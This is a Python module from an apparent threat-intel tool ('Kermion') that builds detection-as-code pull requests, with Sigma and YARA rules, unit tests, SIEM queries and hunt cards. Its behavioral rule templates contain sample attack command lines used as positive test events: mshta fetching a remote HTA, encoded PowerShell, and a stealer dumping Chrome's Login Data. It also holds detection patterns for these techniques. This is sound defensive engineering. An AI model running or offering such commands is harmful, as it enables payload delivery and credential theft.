"""1-Call Detection-as-Code & Hunting PR Packager (CF-086).

Unifies Kermion's operational defense compilers into one Sidecar MCP / CLI deliverable:
  1. Decay- & Hygiene-Gated Indicator Filtering (`IOCDecayEngine`, CF-084) so stale/expired
     or FP-revoked IOCs NEVER enter a Detection-as-Code Pull Request.
  2. Multi-Tier Sigma v2 Generation (Network IOC rules + STP Level 3-4 behavioral TTP rules)
     with automated syntax validation, SPL/KQL/ES|QL transpilation, and synthetic
     Positive/Negative unit test execution (`detections/validator.py`).
  3. Provenance-Linked YARA-X Rule Generation + Benign Goodware Corpus False-Positive Gate.
  4. 3D Threat-Informed Coverage Gap Map (`detections/coverage_gap.py`: DeTT&CT + STP + D3FEND).
  5. Safe Atomic Red Team Emulation YAML + Splunk PEAK/TaHiTI Hunt Cards (`purple.py`).
  6. Ready-to-Merge Git PR Pack (`PR_DESCRIPTION.md`, `manifest.json` with per-file SHA-256s).
"""

from __future__ import annotations

from dataclasses import dataclass, field
from datetime import datetime, timezone
import hashlib
import json
from pathlib import Path
import re
import tempfile
from typing import Any

from ..decay import IOCDecayEngine
from ..models import EntityType
from ..purple import compile_purple_team_package
from ..storage import DualGraphStore
from .coverage_gap import (
    compute_3d_coverage_gaps,
    estimate_rule_stp_level,
    index_existing_detection_rules,
)
from .validator import (
    evaluate_sigma_unit_tests,
    validate_sigma_rule,
    validate_yara_rule,
)


# Built-in benign baseline snippets to catch obvious YARA goodware FP traps even when no external corpus dir is supplied
_BUILTIN_GOODWARE_FIXTURES: dict[str, bytes] = {
    "windows_explorer_benign.bin": b"Microsoft Corporation Windows Explorer C:\\Windows\\explorer.exe kernel32.dll ntdll.dll",
    "chrome_browser_benign.bin": b"Google LLC Chrome Browser chrome.exe google.com cloudflare.com sqlite3.dll",
    "openssl_tls_benign.bin": b"OpenSSL Project libssl libcrypto Let's Encrypt DigiCert Global Root CA",
}

# Behavioral STP Level 3-4 Sigma templates keyed by ATT&CK technique ID
_BEHAVIORAL_SIGMA_TEMPLATES: dict[str, dict[str, Any]] = {
    "T1204.004": {
        "slug": "clickfix_clipboard_execution",
        "title": "ClickFix Explorer Spawning LOLBin With Remote URL (T1204.004)",
        "logsource_category": "process_creation",
        "level": "high",
        "selections": {
            "selection_parent": {"ParentImage|endswith": ["\\explorer.exe"]},
            "selection_child": {
                "Image|endswith": ["\\mshta.exe", "\\powershell.exe", "\\pwsh.exe"],
                "CommandLine|contains": ["http://", "https://"],
            },
        },
        "condition": "selection_parent and selection_child",
        "positive_events": [
            {
                "ParentImage": "C:\\Windows\\explorer.exe",
                "Image": "C:\\Windows\\System32\\mshta.exe",
                "CommandLine": "mshta.exe https://verify-captcha.example/stage.hta",
            }
        ],
        "negative_events": [
            {
                "ParentImage": "C:\\Windows\\System32\\services.exe",
                "Image": "C:\\Windows\\System32\\svchost.exe",
                "CommandLine": "svchost.exe -k netsvcs",
            },
            {
                "ParentImage": "C:\\Windows\\explorer.exe",
                "Image": "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe",
                "CommandLine": "chrome.exe https://intranet.corp.local",
            },
        ],
    },
    "T1059.001": {
        "slug": "encoded_powershell_download_cradle",
        "title": "Suspicious Encoded PowerShell Execution With Download Cradle (T1059.001)",
        "logsource_category": "process_creation",
        "level": "high",
        "selections": {
            "selection_ps": {
                "Image|endswith": ["\\powershell.exe", "\\pwsh.exe"],
                "CommandLine|contains": ["FromBase64String", "-EncodedCommand", "DownloadString"],
            }
        },
        "condition": "selection_ps",
        "positive_events": [
            {
                "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                "CommandLine": "powershell.exe -NoP -EncodedCommand SQBFAFgA",
            }
        ],
        "negative_events": [
            {
                "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                "CommandLine": "powershell.exe -File C:\\ProgramData\\IT\\HealthCheck.ps1",
            },
            {
                "Image": "C:\\Windows\\System32\\cmd.exe",
                "CommandLine": "cmd.exe /c dir C:\\Temp",
            },
        ],
    },
    "T1555.003": {
        "slug": "non_browser_credential_store_access",
        "title": "Suspicious Browser Credential Store Access Pattern (T1555.003)",
        "logsource_category": "process_creation",
        "level": "high",
        "selections": {
            "selection_cred": {
                "CommandLine|contains": ["Chrome\\User Data\\Default\\Login Data", "Edge\\User Data\\Local State"],
            }
        },
        "condition": "selection_cred",
        "positive_events": [
            {
                "Image": "C:\\Users\\Public\\stealer.exe",
                "CommandLine": "stealer.exe --dump C:\\Users\\alice\\AppData\\Local\\Google\\Chrome\\User Data\\Default\\Login Data",
            }
        ],
        "negative_events": [
            {
                "Image": "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe",
                "CommandLine": "chrome.exe --profile-directory=Default",
            }
        ],
    },
    "T1078.004": {
        "slug": "cloud_iam_persistence_key_creation",
        "title": "High-Risk Cloud IAM Access Key or Federation Modification (T1078.004)",
        "logsource_category": "cloud_audit",
        "level": "high",
        "selections": {
            "selection_iam": {
                "eventName": ["CreateAccessKey", "AttachUserPolicy", "UpdateAssumeRolePolicy", "AddApplicationPassword"],
            }
        },
        "condition": "selection_iam",
        "positive_events": [{"eventName": "CreateAccessKey", "sourceIPAddress": "198.51.100.42"}],
        "negative_events": [{"eventName": "DescribeInstances", "sourceIPAddress": "10.0.1.15"}],
    },
}


def _slugify(text: str, max_len: int = 36) -> str:
    slug = re.sub(r"[^a-z0-9]+", "_", (text or "case").lower()).strip("_")
    return (slug or "kermion_case")[:max_len]


def _render_sigma_yaml(
    *,
    title: str,
    rule_id: str,
    description: str,
    receipt_refs: list[str],
    logsource_category: str,
    selections: dict[str, dict[str, list[str]]],
    condition: str,
    level: str,
    tags: list[str],
) -> str:
    lines: list[str] = [
        f"title: {title}",
        f"id: {rule_id}",
        "status: test",
        f"description: {description}",
        "references:",
    ]
    for ref in receipt_refs or ["kermion:local"]:
        lines.append(f"    - 'receipt://{ref}'")
    lines.extend(
        [
            "author: Kermion Detection-as-Code Packager",
            "logsource:",
            f"    category: {logsource_category}",
            "detection:",
        ]
    )
    for sel_name, fields in selections.items():
        lines.append(f"    {sel_name}:")
        for fk, vals in fields.items():
            lines.append(f"        {fk}:")
            for v in vals:
                escaped = str(v).replace("'", "''")
                lines.append(f"            - '{escaped}'")
    lines.extend(
        [
            f"    condition: {condition}",
            "falsepositives:",
            "    - Validate against local corporate allowlists and authorized IT automation baselines.",
            f"level: {level}",
            "tags:",
        ]
    )
    for tag in tags:
        lines.append(f"    - {tag}")
    return "\n".join(lines) + "\n"


@dataclass
class SigmaPRArtifact:
    filename: str
    title: str
    rule_kind: str  # ioc_dns | ioc_network_ip | behavioral_ttp
    stp_level: int
    yaml_text: str
    valid: bool
    compiler_used: str
    errors: list[str] = field(default_factory=list)
    warnings: list[str] = field(default_factory=list)
    transpiled_queries: dict[str, str] = field(default_factory=dict)
    unit_test_passed: bool = False
    positive_hits: int = 0
    positive_total: int = 0
    negative_false_positives: int = 0
    negative_total: int = 0
    positive_events: list[dict[str, Any]] = field(default_factory=list)
    negative_events: list[dict[str, Any]] = field(default_factory=list)

    def to_dict(self) -> dict[str, Any]:
        return {
            "filename": self.filename,
            "title": self.title,
            "rule_kind": self.rule_kind,
            "stp_level": self.stp_level,
            "valid": self.valid,
            "compiler_used": self.compiler_used,
            "errors": self.errors,
            "warnings": self.warnings,
            "transpiled_queries": self.transpiled_queries,
            "unit_tests": {
                "passed": self.unit_test_passed,
                "positive_hits": self.positive_hits,
                "positive_total": self.positive_total,
                "negative_false_positives": self.negative_false_positives,
                "negative_total": self.negative_total,
            },
        }


@dataclass
class DetectionPRBundleResult:
    investigation_id: str
    title: str
    tlp: str
    pr_ready: bool
    blocking_reasons: list[str]
    active_ioc_count: int
    suppressed_decay_count: int
    suppressed_fp_count: int
    suppressed_hygiene_count: int
    sigma_artifacts: list[SigmaPRArtifact]
    yara_filename: str
    yara_valid: bool
    yara_compiler_used: str
    yara_errors: list[str]
    yara_warnings: list[str]
    yara_goodware_fp_hits: list[str]
    coverage_gap_summary: dict[str, int]
    hunt_cards_count: int
    pr_description_md: str
    files: dict[str, str] = field(default_factory=dict)
    file_sha256s: dict[str, str] = field(default_factory=dict)
    written_dir: str | None = None

    def to_dict(self, *, include_files: bool = False) -> dict[str, Any]:
        out: dict[str, Any] = {
            "investigation_id": self.investigation_id,
            "title": self.title,
            "tlp": self.tlp,
            "pr_ready": self.pr_ready,
            "blocking_reasons": self.blocking_reasons,
            "decay_gate": {
                "active_iocs_included": self.active_ioc_count,
                "suppressed_expired_or_low_score": self.suppressed_decay_count,
                "suppressed_revoked_fp": self.suppressed_fp_count,
                "suppressed_hygiene": self.suppressed_hygiene_count,
            },
            "sigma_rules": [s.to_dict() for s in self.sigma_artifacts],
            "yara_rule": {
                "filename": self.yara_filename,
                "valid": self.yara_valid,
                "compiler_used": self.yara_compiler_used,
                "errors": self.yara_errors,
                "warnings": self.yara_warnings,
                "goodware_fp_hits": self.yara_goodware_fp_hits,
            },
            "coverage_gap_summary": self.coverage_gap_summary,
            "hunt_cards_count": self.hunt_cards_count,
            "files_manifest": self.file_sha256s,
            "written_dir": self.written_dir,
        }
        if include_files:
            out["files"] = self.files
        return out


class DetectionPRPackager:
    """Compiles a validated, decay-gated, zero-FP Detection-as-Code PR bundle in 1 call."""

    def __init__(self, decay_engine: IOCDecayEngine | None = None) -> None:
        self.decay = decay_engine or IOCDecayEngine()

    def build_pr_bundle(
        self,
        store: DualGraphStore,
        investigation_id: str,
        *,
        out_dir: str | Path | None = None,
        min_decay_score: float = 60.0,
        goodware_corpus_dir: str | Path | None = None,
        existing_rules_dir: str | Path | None = None,
        available_telemetry: set[str] | None = None,
        as_of_utc: datetime | None = None,
    ) -> DetectionPRBundleResult:
        """Build (and optionally write) a ready-to-merge Detection-as-Code & Hunting PR pack."""
        inv = store.get_investigation(investigation_id)
        if not inv:
            raise ValueError(f"Investigation '{investigation_id}' not found.")

        now = as_of_utc.astimezone(timezone.utc) if as_of_utc is not None else datetime.now(timezone.utc)
        slug = _slugify(inv.title)
        receipts = store.get_investigation_receipts(inv.id, include_retracted=False)
        receipt_refs = [f"{r.source_name}:{r.content_sha256[:12]}" for r in receipts[:8]]
        tlp_tag = f"tlp.{inv.tlp_level.value.lower().replace('+', '_')}"

        # 1. Decay & Hygiene Gate (CF-084): only active, confirmed, non-revoked IOCs!
        wl = self.decay.compile_watchlist(
            store,
            inv.id,
            active_only=True,
            min_score=min_decay_score,
            include_hunting_leads=False,
            as_of_utc=now,
        )
        active_domains = [a.canonical_value for a in wl.active_indicators if a.entity_type == EntityType.DOMAIN.value]
        active_ips = [a.canonical_value for a in wl.active_indicators if a.entity_type == EntityType.IP.value]
        active_exfil = [
            a.canonical_value
            for a in wl.active_indicators
            if a.entity_type in (EntityType.TELEGRAM_BOT.value, EntityType.DISCORD_WEBHOOK.value)
        ]
        ttps = sorted(
            {
                a.canonical_value.upper()
                for a in wl.persistent_knowledge
                if a.entity_type == EntityType.ATTACK_PATTERN.value
            }
        )
        base_tags = [tlp_tag] + [f"attack.{t.lower()}" for t in ttps]

        sigma_artifacts: list[SigmaPRArtifact] = []

        # 2a. Sigma v2 DNS IOC rule (if active clean domains exist)
        if active_domains:
            dns_yaml = _render_sigma_yaml(
                title=f"Kermion Active Campaign DNS Infrastructure - {inv.title}",
                rule_id=f"{inv.id}-dns",
                description=(
                    f"Decay- and hygiene-gated DNS detection for active confirmed infrastructure from {inv.id} "
                    f"(min_decay_score={min_decay_score})."
                ),
                receipt_refs=receipt_refs,
                logsource_category="dns_query",
                selections={"selection_domains": {"query|endswith": active_domains[:25]}},
                condition="selection_domains",
                level="high",
                tags=base_tags,
            )
            pos_ev = [{"query": f"sub.{dom}"} for dom in active_domains[:5]]
            neg_ev = [
                {"query": "updates.microsoft.com"},
                {"query": "cdn.cloudflare.net"},
                {"query": "api.github.com"},
            ]
            sigma_artifacts.append(
                self._validate_and_test_sigma(
                    filename=f"rules/sigma/{slug}_dns.yml",
                    title=f"Kermion Active Campaign DNS Infrastructure - {inv.title}",
                    rule_kind="ioc_dns",
                    yaml_text=dns_yaml,
                    positive_events=pos_ev,
                    negative_events=neg_ev,
                )
            )

        # 2b. Sigma v2 Network IP IOC rule (if active clean IPs exist)
        if active_ips:
            ip_yaml = _render_sigma_yaml(
                title=f"Kermion Active Campaign C2 IP Connections - {inv.title}",
                rule_id=f"{inv.id}-netip",
                description=(
                    f"Decay- and hygiene-gated outbound network detection for active confirmed C2 IPs from {inv.id} "
                    f"(min_decay_score={min_decay_score})."
                ),
                receipt_refs=receipt_refs,
                logsource_category="network_connection",
                selections={"selection_c2_ip": {"DestinationIp": active_ips[:25]}},
                condition="selection_c2_ip",
                level="high",
                tags=base_tags,
            )
            pos_ev = [{"DestinationIp": ip} for ip in active_ips[:5]]
            neg_ev = [
                {"DestinationIp": "1.1.1.1"},
                {"DestinationIp": "8.8.8.8"},
                {"DestinationIp": "10.0.0.5"},
            ]
            sigma_artifacts.append(
                self._validate_and_test_sigma(
                    filename=f"rules/sigma/{slug}_network_ip.yml",
                    title=f"Kermion Active Campaign C2 IP Connections - {inv.title}",
                    rule_kind="ioc_network_ip",
                    yaml_text=ip_yaml,
                    positive_events=pos_ev,
                    negative_events=neg_ev,
                )
            )

        # 2c. Behavioral STP Level 3-4 Sigma v2 rules for observed ATT&CK techniques
        for tid in ttps:
            tpl = _BEHAVIORAL_SIGMA_TEMPLATES.get(tid)
            if not tpl:
                continue
            beh_yaml = _render_sigma_yaml(
                title=f"{tpl['title']} - {inv.title}",
                rule_id=f"{inv.id}-{tpl['slug']}",
                description=f"Behavioral STP detection mapped to {tid} from investigation {inv.id}.",
                receipt_refs=receipt_refs,
                logsource_category=tpl["logsource_category"],
                selections=tpl["selections"],
                condition=tpl["condition"],
                level=tpl["level"],
                tags=[tlp_tag, f"attack.{tid.lower()}"],
            )
            sigma_artifacts.append(
                self._validate_and_test_sigma(
                    filename=f"rules/sigma/{slug}_{tpl['slug']}.yml",
                    title=f"{tpl['title']} - {inv.title}",
                    rule_kind="behavioral_ttp",
                    yaml_text=beh_yaml,
                    positive_events=list(tpl["positive_events"]),
                    negative_events=list(tpl["negative_events"]),
                )
            )

        # 3. Provenance-Linked YARA-X Rule + Goodware FP Gate
        yara_filename = f"rules/yara/{slug}.yar"
        safe_rule_name = re.sub(r"[^a-zA-Z0-9_]", "_", f"Kermion_{slug}")[:48]
        yara_strings: list[str] = []
        idx = 1
        for dom in active_domains[:10]:
            yara_strings.append(f'        $dom_{idx} = "{dom}" ascii wide nocase')
            idx += 1
        for ip in active_ips[:10]:
            yara_strings.append(f'        $ip_{idx} = "{ip}" ascii wide')
            idx += 1
        for tok in active_exfil[:5]:
            yara_strings.append(f'        $exfil_{idx} = "{tok}" ascii wide')
            idx += 1
        has_real_yara_strings = bool(yara_strings)
        if not yara_strings:
            yara_strings.append('        $kermion_marker = "KERMION_NO_ACTIVE_DECAY_STRINGS" ascii')

        yara_text = "\n".join(
            [
                f"rule {safe_rule_name} {{",
                "    meta:",
                f'        description = "Decay-gated YARA-X rule for {inv.title}"',
                f'        investigation_id = "{inv.id}"',
                f'        tlp = "{inv.tlp_level.value}"',
                f'        min_decay_score = "{min_decay_score}"',
                f'        evidence_receipts = "{", ".join(receipt_refs)}"',
                "    strings:",
                *yara_strings,
                "    condition:",
                "        any of them",
                "}",
            ]
        ) + "\n"

        if goodware_corpus_dir is not None:
            yara_val = validate_yara_rule(yara_text, goodware_corpus_dir=goodware_corpus_dir)
        else:
            with tempfile.TemporaryDirectory(prefix="kermion_goodware_") as gw_tmp:
                gw_path = Path(gw_tmp)
                for fname, payload in _BUILTIN_GOODWARE_FIXTURES.items():
                    (gw_path / fname).write_bytes(payload)
                yara_val = validate_yara_rule(yara_text, goodware_corpus_dir=gw_path)

        # 4. 3D DeTT&CT Coverage Gap Map + PEAK Hunt Cards + Atomic Red Team YAML
        existing_rules = index_existing_detection_rules(existing_rules_dir) if existing_rules_dir else []
        cov_report = compute_3d_coverage_gaps(
            store,
            inv.id,
            existing_rules=existing_rules,
            available_telemetry=available_telemetry,
        )
        purple_pkg = compile_purple_team_package(store, inv.id)

        # 5. Assemble SIEM transpiled query packs, unit tests JSON, Hunt Cards Markdown, and PR_DESCRIPTION.md
        spl_blocks: list[str] = []
        kql_blocks: list[str] = []
        esql_blocks: list[str] = []
        unit_test_manifest: list[dict[str, Any]] = []

        for sa in sigma_artifacts:
            if sa.transpiled_queries.get("splunk_spl"):
                spl_blocks.append(f"# {sa.title} ({sa.filename})\n{sa.transpiled_queries['splunk_spl']}\n")
            if sa.transpiled_queries.get("sentinel_kql"):
                kql_blocks.append(f"// {sa.title} ({sa.filename})\n{sa.transpiled_queries['sentinel_kql']}\n")
            if sa.transpiled_queries.get("elastic_esql"):
                esql_blocks.append(f"// {sa.title} ({sa.filename})\n{sa.transpiled_queries['elastic_esql']}\n")
            unit_test_manifest.append(
                {
                    "rule_file": sa.filename,
                    "title": sa.title,
                    "passed": sa.unit_test_passed,
                    "positive_hits": sa.positive_hits,
                    "positive_total": sa.positive_total,
                    "negative_false_positives": sa.negative_false_positives,
                    "negative_total": sa.negative_total,
                    "positive_events": sa.positive_events,
                    "negative_events": sa.negative_events,
                }
            )

        hunt_md_lines = [
            f"# PEAK / TaHiTI Threat Hunting Hypothesis Cards — {inv.title}",
            "",
            f"**Investigation ID:** `{inv.id}` · **TLP:** `TLP:{inv.tlp_level.value}` · **Generated:** `{now.isoformat()}`",
            "",
        ]
        if purple_pkg.hunt_cards:
            for card in purple_pkg.hunt_cards:
                hunt_md_lines.extend(
                    [
                        f"## {card.card_id}: `{card.technique_id}`",
                        f"- **ABLE Statement:** {card.actor_behavior_location_evidence}",
                        f"- **Expected Telemetry:** {card.expected_telemetry}",
                        f"- **Sentinel KQL:** `{card.hunt_kql}`",
                        f"- **Splunk SPL:** `{card.hunt_spl}`",
                        f"- **Benign Baseline Exclusions:** {card.benign_exclusions}",
                        f"- **Falsification Criteria:** {card.falsification_criteria}",
                        "",
                    ]
                )
        else:
            hunt_md_lines.append("No ATT&CK techniques recorded in this investigation yet.\n")
        hunt_cards_md = "\n".join(hunt_md_lines) + "\n"

        # 6. PR Readiness Gate (fail loudly if ANY rule or FP test fails!)
        blocking_reasons: list[str] = []
        if not sigma_artifacts and not has_real_yara_strings and not purple_pkg.hunt_cards:
            blocking_reasons.append("No active decay-passing IOCs or ATT&CK TTPs available to package.")
        for sa in sigma_artifacts:
            if not sa.valid:
                blocking_reasons.append(f"Sigma validation failed for {sa.filename}: {'; '.join(sa.errors)}")
            if not sa.unit_test_passed:
                blocking_reasons.append(
                    f"Sigma unit test failed for {sa.filename} "
                    f"(pos={sa.positive_hits}/{sa.positive_total}, neg_fp={sa.negative_false_positives}/{sa.negative_total})"
                )
        if not yara_val.valid:
            blocking_reasons.append(f"YARA-X validation/FP gate failed: {'; '.join(yara_val.errors)}")
        pr_ready = len(blocking_reasons) == 0

        # 7. Render PR_DESCRIPTION.md
        pr_lines = [
            f"# Detection-as-Code PR: {inv.title}",
            "",
            f"**Status:** `{'READY_TO_MERGE' if pr_ready else 'BLOCKED_QUALITY_GATE'}`  ",
            f"**Investigation ID:** `{inv.id}` · **TLP:** `TLP:{inv.tlp_level.value}` · **Generated UTC:** `{now.isoformat()}`  ",
            f"**Evidence Receipts Cited:** `{len(receipt_refs)}` ({', '.join(f'`{r}`' for r in receipt_refs) or 'local'})",
            "",
            "## 1. Decay & Hygiene Gate Summary",
            f"- **Active Confirmed IOCs Included (score >= {min_decay_score}):** `{wl.active_blocklist_count}`",
            f"- **Suppressed (Expired / Below Min Score):** `{wl.expired_count}`",
            f"- **Suppressed (Analyst False Positive Revoked):** `{wl.revoked_fp_count}`",
            f"- **Suppressed (Pivot Hygiene CDN/Sinkhole/Private):** `{wl.hygiene_excluded_count}`",
            "",
            "## 2. Detection Validation & Unit-Test Matrix",
            "| Rule Artifact | Kind | STP Tier | Valid | Positive Recall | Negative FPs |",
            "| :--- | :--- | :---: | :---: | :---: | :---: |",
        ]
        for sa in sigma_artifacts:
            pr_lines.append(
                f"| `{sa.filename}` | `{sa.rule_kind}` | `STP {sa.stp_level}/5` | "
                f"`{'PASS' if sa.valid else 'FAIL'}` | `{sa.positive_hits}/{sa.positive_total}` | `{sa.negative_false_positives}/{sa.negative_total}` |"
            )
        pr_lines.append(
            f"| `{yara_filename}` | `yara_x` | `STP 1/5` | "
            f"`{'PASS' if yara_val.valid else 'FAIL'}` | `n/a` | `{len(yara_val.goodware_fp_hits)}` goodware hits |"
        )
        if blocking_reasons:
            pr_lines.extend(["", "## Blocking Quality Gate Failures"])
            for br in blocking_reasons:
                pr_lines.append(f"- {br}")
        pr_lines.extend(
            [
                "",
                "## 3. 3D DeTT&CT Coverage Gap Summary",
                cov_report.to_markdown(),
                "## 4. Threat Hunting & Purple-Team Deliverables",
                f"- **PEAK/TaHiTI Hunt Cards:** `{len(purple_pkg.hunt_cards)}` (`hunting/peak_hunt_cards.md`)",
                "- **Atomic Red Team Validation Plan:** `hunting/atomic_red_team.yml`",
                "- **Compiled SIEM Queries:** `queries/splunk_spl.txt`, `queries/sentinel_kql.kql`, `queries/elastic_esql.esql`",
            ]
        )
        pr_description_md = "\n".join(pr_lines) + "\n"

        # Assemble complete file map
        files: dict[str, str] = {
            "PR_DESCRIPTION.md": pr_description_md,
            yara_filename: yara_text,
            "queries/splunk_spl.txt": "\n".join(spl_blocks) if spl_blocks else "# No Sigma SPL rules generated.\n",
            "queries/sentinel_kql.kql": "\n".join(kql_blocks) if kql_blocks else "// No Sigma KQL rules generated.\n",
            "queries/elastic_esql.esql": "\n".join(esql_blocks) if esql_blocks else "// No Sigma ES|QL rules generated.\n",
            "tests/sigma_unit_tests.json": json.dumps(unit_test_manifest, indent=2, ensure_ascii=False) + "\n",
            "hunting/peak_hunt_cards.md": hunt_cards_md,
            "hunting/atomic_red_team.yml": purple_pkg.atomic_red_team_yaml,
            "coverage/dettect_3d_gaps.md": cov_report.to_markdown(),
        }
        for sa in sigma_artifacts:
            files[sa.filename] = sa.yaml_text

        file_sha256s = {
            rel: hashlib.sha256(content.encode("utf-8")).hexdigest()
            for rel, content in sorted(files.items())
        }
        manifest_obj = {
            "schema": "kermion.detection_pr_bundle.v1",
            "investigation_id": inv.id,
            "tlp": inv.tlp_level.value,
            "generated_utc": now.isoformat(),
            "pr_ready": pr_ready,
            "blocking_reasons": blocking_reasons,
            "files": file_sha256s,
        }
        files["manifest.json"] = json.dumps(manifest_obj, indent=2, ensure_ascii=False) + "\n"
        file_sha256s["manifest.json"] = hashlib.sha256(files["manifest.json"].encode("utf-8")).hexdigest()

        written_dir: str | None = None
        if out_dir is not None:
            out_root = Path(out_dir)
            out_root.mkdir(parents=True, exist_ok=True)
            for rel_path, content in files.items():
                dest = out_root / rel_path
                dest.parent.mkdir(parents=True, exist_ok=True)
                dest.write_text(content, encoding="utf-8", newline="\n")
            written_dir = str(out_root.resolve())

        store.append_audit(
            event_type="detection_pr_bundle_exported",
            actor="packager:detection_as_code",
            payload={
                "pr_ready": pr_ready,
                "sigma_rules": len(sigma_artifacts),
                "yara_valid": yara_val.valid,
                "hunt_cards": len(purple_pkg.hunt_cards),
                "active_iocs": wl.active_blocklist_count,
                "suppressed_fp": wl.revoked_fp_count,
                "written_dir": written_dir or "inline",
            },
            investigation_id=inv.id,
        )

        return DetectionPRBundleResult(
            investigation_id=inv.id,
            title=inv.title,
            tlp=inv.tlp_level.value,
            pr_ready=pr_ready,
            blocking_reasons=blocking_reasons,
            active_ioc_count=wl.active_blocklist_count,
            suppressed_decay_count=wl.expired_count,
            suppressed_fp_count=wl.revoked_fp_count,
            suppressed_hygiene_count=wl.hygiene_excluded_count,
            sigma_artifacts=sigma_artifacts,
            yara_filename=yara_filename,
            yara_valid=yara_val.valid,
            yara_compiler_used=yara_val.compiler_used,
            yara_errors=yara_val.errors,
            yara_warnings=yara_val.warnings,
            yara_goodware_fp_hits=yara_val.goodware_fp_hits,
            coverage_gap_summary={
                "observed_ttps": cov_report.observed_ttp_count,
                "resilient": cov_report.resilient_count,
                "brittle": cov_report.brittle_count,
                "uncovered": cov_report.uncovered_count,
            },
            hunt_cards_count=len(purple_pkg.hunt_cards),
            pr_description_md=pr_description_md,
            files=files,
            file_sha256s=file_sha256s,
            written_dir=written_dir,
        )

    @staticmethod
    def _validate_and_test_sigma(
        *,
        filename: str,
        title: str,
        rule_kind: str,
        yaml_text: str,
        positive_events: list[dict[str, Any]],
        negative_events: list[dict[str, Any]],
    ) -> SigmaPRArtifact:
        val = validate_sigma_rule(yaml_text)
        ut = evaluate_sigma_unit_tests(yaml_text, positive_events, negative_events)
        stp_level, _ = estimate_rule_stp_level(yaml_text)
        return SigmaPRArtifact(
            filename=filename,
            title=title,
            rule_kind=rule_kind,
            stp_level=stp_level,
            yaml_text=yaml_text,
            valid=val.valid,
            compiler_used=val.compiler_used,
            errors=val.errors,
            warnings=val.warnings,
            transpiled_queries=val.transpiled_queries,
            unit_test_passed=ut.passed,
            positive_hits=ut.positive_hits,
            positive_total=ut.positive_total,
            negative_false_positives=ut.negative_false_positives,
            negative_total=ut.negative_total,
            positive_events=positive_events,
            negative_events=negative_events,
        )
